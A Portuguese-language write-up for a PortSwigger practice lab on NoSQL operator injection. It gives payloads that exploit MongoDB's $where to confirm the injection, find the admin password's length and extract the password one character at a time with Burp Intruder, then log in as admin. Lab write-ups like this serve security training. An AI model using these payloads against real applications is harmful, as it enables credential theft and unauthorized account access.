# Lab 03 — Exploiting NoSQL Operator Injection to Extract Data

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-extract-data  
**Categoria:** NoSQL Injection

## Objetivo
Extrair a senha do administrador caractere por caractere usando injeção de operadores MongoDB via condições booleanas no endpoint de busca de usuários.

## Vulnerabilidade
O endpoint de busca de usuários (ex: `/users/NOME`) é vulnerável a injeção de sintaxe NoSQL. A aplicação constrói queries usando o valor da URL diretamente em expressões JavaScript via operador `$where`. Ao injetar condições booleanas, é possível inferir informações sobre campos privados (como `password`) um caractere por vez, baseado no comportamento (retornar ou não retornar dados).

## Passos para resolver
1. Identifique o endpoint vulnerável de busca: `/users/wiener`.
2. Confirme injeção de sintaxe com aspas simples:
   ```
   /users/wiener'
   ```
3. Valide condições booleanas:
   - Verdadeiro: `/users/wiener' && '1'=='1` → dados retornados
   - Falso: `/users/wiener' && '1'=='2` → "Could not find user"
4. Determine o comprimento da senha por bisecção.
5. Configure o Burp Intruder (Cluster Bomb) para extrair cada caractere.
6. Monte a senha e faça login como admin.
7. Acesse o painel admin e delete `carlos`.

## Payload / Script

**Confirmação de injeção:**
```
/users/wiener'              → erro
/users/wiener' && '1'=='1  → dados (verdadeiro)
/users/wiener' && '1'=='2  → "Could not find user" (falso)
```

**Determinar comprimento da senha:**
```
/users/administrator' && this.password.length < 30 || 'a'=='b
/users/administrator' && this.password.length < 10 || 'a'=='b
/users/administrator' && this.password.length < 8  || 'a'=='b
```
*(a senha tem 8 caracteres no lab — ajustar por bisecção)*

**Extrair cada caractere (Burp Intruder — Cluster Bomb):**
```
/users/administrator' && this.password[§POSICAO§]=='§CHAR§' || 'a'=='b
```

- Payload 1 (POSICAO): números `0` a `7`
- Payload 2 (CHAR): letras `a-z` e dígitos `0-9`

**Filtrar respostas:** Procure por status 200 com conteúdo do usuário (diferente da mensagem "Could not find user").

## Por que funciona
As expressões JavaScript injetadas são avaliadas no contexto do operador `$where` do MongoDB, que executa JavaScript no lado do servidor. A expressão `this.password[N]=='X'` acessa o N-ésimo caractere da propriedade `password` do documento sendo avaliado. Se o caractere correto é fornecido, a condição é verdadeira e o usuário é retornado (resposta diferente). Se errado, a condição é falsa e "Could not find user" é retornado. Repetindo para cada posição e testando todos os caracteres possíveis, a senha completa é reconstruída através de ~200-300 requisições (8 posições × 36 caracteres possíveis).
